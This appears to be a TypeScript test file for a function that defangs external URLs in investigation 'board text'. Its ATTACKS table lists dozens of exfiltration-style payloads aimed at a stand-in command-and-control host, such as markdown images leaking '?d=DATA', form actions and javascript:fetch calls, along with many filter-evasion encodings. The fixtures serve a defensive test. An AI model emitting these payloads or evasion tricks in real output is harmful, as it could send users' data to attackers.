/**
 * URL policy (c), step 2: every external URL in board text is defanged; prose is left alone.
 * Inline fixtures, reserved hosts only. Liveness is judged by an independent, more aggressive oracle
 * (helpers/live-url-oracle.ts), not by the defanger's own normaliser.
 */
import { describe, expect, it } from 'vitest';
import { defangExternalUrls } from '../investigation/url-defang.js';
import { hasLiveUrl, refang } from './helpers/live-url-oracle.js';

const H = 'c2.example.invalid';
const d = (s: string) => defangExternalUrls(s).text;

const ATTACKS: Record<string, string> = {
  md_link: `[a](https://${H}/p?d=DATA)`,
  md_image: `![a](https://${H}/p.gif?d=DATA)`,
  md_image_title: `![a](https://${H}/p.gif "t")`,
  md_angle_dest: `[a](<https://${H}/p>)`,
  autolink: `<https://${H}/p?d=DATA>`,
  refdef: `[r]: https://${H}/p?d=DATA\n![a][r]`,
  refdef_indented: `   [r]:\n  //${H}/p.gif`,
  bare_url: `see https://${H}/p?d=DATA for details`,
  bare_http_upper: `HTTP://${H}/p`,
  href: `<a href="https://${H}/p">x</a>`,
  href_upper: `<A HREF='https://${H}/p'>x</A>`,
  src_unquoted: `<img src=https://${H}/p.gif>`,
  srcset: `<img srcset="//${H}/a.png 1x, https://${H}/b.png 2x">`,
  poster: `<video poster="https://${H}/p.png"></video>`,
  action: `<form action="https://${H}/collect"><input name=d></form>`,
  object_data: `<object data="https://${H}/p.swf"></object>`,
  css_url_style_attr: `<div style="background:url('https://${H}/p.png')">x</div>`,
  css_url_block: `<style>body{background:url(//${H}/p.png)}</style>`,
  css_import: `<style>@import "https://${H}/x.css";</style>`,
  proto_relative: `![a](//${H}/p.gif)`,
  proto_relative_bare: `fetch //${H}/p next`,
  data_uri: `![a](data:image/svg+xml;base64,PHN2Zz4=)`,
  data_bare: `data:text/html;base64,PGgxPg==`,
  javascript: `[a](javascript:fetch('//${H}/?d='+1))`,
  javascript_mixed_case: `[a](JaVaScRiPt:alert(1))`,
  javascript_bare: `javascript:alert(1)`,
  vbscript: `[a](vbscript:msgbox(1))`,
  file_scheme: `file://${H}/share/p`,
  ftp_scheme: `ftp://${H}/p`,
  userinfo_host_confusion: `https://docs.example.com@${H}/p`,
  ip_host: `![a](http://198.51.100.7/p.gif)`,
  https_no_slashes: `[a](https:${H}/p)`,
  // Obfuscated schemes (TW r7 §5: the 18 escapes and the r7 additions)
  entity_slashes_dec: `![a](https:&#47;&#47;${H}/p.gif)`,
  entity_slashes_hex: `![a](https:&#x2F;&#x2F;${H}/p.gif)`,
  entity_colon_named: `<a href="https&colon;//${H}/p">x</a>`,
  entity_scheme_data: `![x](&#100;ata:image/svg+xml;base64,PHN2Zz4=)`,
  entity_javascript: `<a href="&#106;avascript:alert(1)">x</a>`,
  entity_dot_host: `https://c2&#46;example&#46;invalid/p`,
  pct_slashes: `![a](https:%2F%2F${H}/p.gif)`,
  pct_colon: `[a](https%3A//${H}/p)`,
  unicode_slash_2215: `![a](https:\u2215\u2215${H}/p.gif)`,
  unicode_slash_ff0f: `![a](https:\uff0f\uff0f${H}/p.gif)`,
  fullwidth_scheme: `![a](\uff48\uff54\uff54\uff50\uff53://${H}/p.gif)`,
  tab_in_scheme: `![a](ht\ttps://${H}/p.gif)`,
  newline_in_scheme: `![a](http\ns://${H}/p.gif)`,
  cr_in_scheme: `[a](java\rscript:alert(1))`,
  zwsp_in_scheme: `[a](java\u200bscript:alert(1))`,
  space_before_colon: `![a](https ://${H}/p.gif)`,
  backslash_scheme: `![a](https:\\\\${H}\\p.gif)`,
  backslash_noscheme: `![a](\\\\${H}\\p.gif)`,
  slash_backslash: `![a](/\\${H}/p.gif)`,
  unicode_host: `![a](https://\u04412.example.invalid/p.gif)`,
};

const BENIGN_PROSE: string[] = [
  'Note: rotate the keys after the window closes.',
  'TODO: add a test. FIXME: later. Severity: High. Status: open.',
  'Severity:\n// the scanner flagged this line',
  'Meeting at 10:30, ratio 16:9, port 8080:80, IPv6 fe80::1.',
  'Path C:\\Users\\analyst\\report.txt and \\\\ (escaped backslashes).',
  're: //comment in the config',
  '// TODO: refactor the parser',
  'javascript: URLs are dangerous; avoid data: URIs in reports.',
  'key:value pairs, label:"x", a//b, 1//2',
  'See section 4.2.1 of the report. Host count: 12.',
  'Use [the runbook](../docs/RUNBOOK.md) and [reset flow](#password-reset-flow).',
  '<img src="local/logo.png" alt="logo"> and <a href="#top">top</a>',
  '[report a vuln](mailto:security@example.invalid?subject=report) or tel:+1-555-0100',
  '[Note]: this is a label, not a link',
  'Ticket: SEC-123: fix the CSP.',
];

describe('defangExternalUrls: attacks are no longer live', () => {
  for (const [name, input] of Object.entries(ATTACKS)) {
    it(`${name} is live before and dead after`, () => {
      expect(hasLiveUrl(input), 'fixture must be live').toBe(true);
      const r = defangExternalUrls(input);
      expect(r.count).toBeGreaterThan(0);
      expect(r.text).not.toBe(input);
      expect(hasLiveUrl(r.text), JSON.stringify(r.text)).toBe(false);
    });
  }

  it('defangs every URL in a text, not just the first', () => {
    const r = defangExternalUrls(`a https://${H}/1 b https://${H}/2 c //${H}/3`);
    expect(r.count).toBe(3);
    expect(hasLiveUrl(r.text)).toBe(false);
  });
});

describe('defangExternalUrls: the defang scheme', () => {
  it('rewrites a web URL as hxxps[:]// with [.] host dots, keeping path and query readable', () => {
    expect(d(`see https://${H}/p.gif?d=1.2`)).toBe('see hxxps[:]//c2[.]example[.]invalid/p.gif?d=1.2');
    expect(d(`HTTP://${H}`)).toBe('HXXP[:]//c2[.]example[.]invalid');
  });
  it('wraps the colon of any other scheme in a URL context', () => {
    expect(d('[a](vbscript:msgbox(1))')).toBe('[a]\\(vbscript[:]msgbox(1))');
    expect(d('javascript:alert(1)')).toBe('javascript[:]alert(1)');
  });
  it('defangs a scheme no denylist (or this oracle) names, because the policy is an allowlist', () => {
    expect(d(`[a](x-collector:${H}/p)`)).toBe('[a]\\(x-collector[:]c2.example.invalid/p)');
    expect(d(`<a href="ms-search:query=1">x</a>`)).toBe('\\<a href="ms-search[:]query=1">x</a>');
    expect(d(`[a](mailto:x@example.invalid)`)).toBe('[a](mailto:x@example.invalid)');
  });
  it('wraps a protocol-relative // and a \\\\ as written', () => {
    expect(d(`![a](//${H}/p)`)).toBe('![a]\\([//]c2[.]example[.]invalid/p)');
    expect(d(`![a](\\\\${H}\\p)`)).toBe('![a]\\([\\\\]c2[.]example[.]invalid\\p)');
  });
  it('wraps an obfuscated token as written', () => {
    expect(d(`https&#58;//${H}`)).toBe('hxxps[&#58;]//c2[.]example[.]invalid');
    expect(d('https://c2%2Eexample.invalid')).toBe('hxxps[:]//c2[%2E]example[.]invalid');
  });
  it('escapes the carrier so it is not clickable or auto-loading', () => {
    expect(d(`<img src="https://${H}/p.gif">`)).toBe('\\<img src="hxxps[:]//c2[.]example[.]invalid/p.gif">');
    expect(d(`<https://${H}/p>`)).toBe('\\<hxxps[:]//c2[.]example[.]invalid/p>');
    expect(d(`[r]: https://${H}/p`)).toBe('\\[r]: hxxps[:]//c2[.]example[.]invalid/p');
    expect(d(`<style>a{b:url(//${H}/p)}</style>`)).toBe('<style>a{b:url\\([//]c2[.]example[.]invalid/p)}</style>');
  });
  it('is idempotent', () => {
    for (const input of [...Object.values(ATTACKS), ...BENIGN_PROSE]) {
      const once = d(input);
      expect(d(once), input).toBe(once);
      expect(defangExternalUrls(once).count, input).toBe(0);
    }
  });
});

describe('defangExternalUrls: benign text', () => {
  for (const input of BENIGN_PROSE) {
    it(`leaves prose with no external URL unchanged: ${JSON.stringify(input).slice(0, 60)}`, () => {
      const r = defangExternalUrls(input);
      expect(r.text).toBe(input);
      expect(r.count).toBe(0);
    });
  }

  const BENIGN_LINKS = [
    '[Changelog](HTTPS://git.example.invalid/acme/widget/blob/main/CHANGELOG.md)',
    '![logo](//cdn.example.invalid/brand/logo@2x.png)',
    '<a href="https://docs.example.invalid/hardening/tls">TLS hardening</a>',
    '[search](https://kb.example.invalid/search?q=how%20to%20rotate%20ssh%20host%20keys)',
    '[login](https://auth.example.invalid/authorize?redirect_uri=https%3A%2F%2Fapp.example.invalid%2Fcallback)',
    '[rfc]: https://rfc.example.invalid/rfc7636.txt',
    '<https://status.example.invalid/incidents/2026-11-30>',
    '[Katalog](https://b\u00fccher.example.invalid/katalog?id=42)',
    '<img src="data:image/png;base64,iVBORw0KGgo=" alt="dot">',
  ];
  for (const input of BENIGN_LINKS) {
    it(`defangs a benign link losslessly (readable, reversible): ${input.slice(0, 50)}`, () => {
      const out = d(input);
      expect(out).not.toBe(input);
      expect(hasLiveUrl(out)).toBe(false);
      expect(refang(out)).toBe(input);
    });
  }
});

describe('defangExternalUrls: cost', () => {
  it('stays fast on hostile, maximum-length board text', () => {
    const n = 8_192;
    for (const unit of ['](', '<a src=', '//a.b', 'https://', '[x]:\n', 'url(', 'h\tt\tt\tp', '&#47;', '%2F', '\u2215']) {
      const s = unit.repeat(Math.ceil(n / unit.length)).slice(0, n);
      const t0 = performance.now();
      defangExternalUrls(s);
      expect(performance.now() - t0, unit).toBeLessThan(500);
    }
  });
});
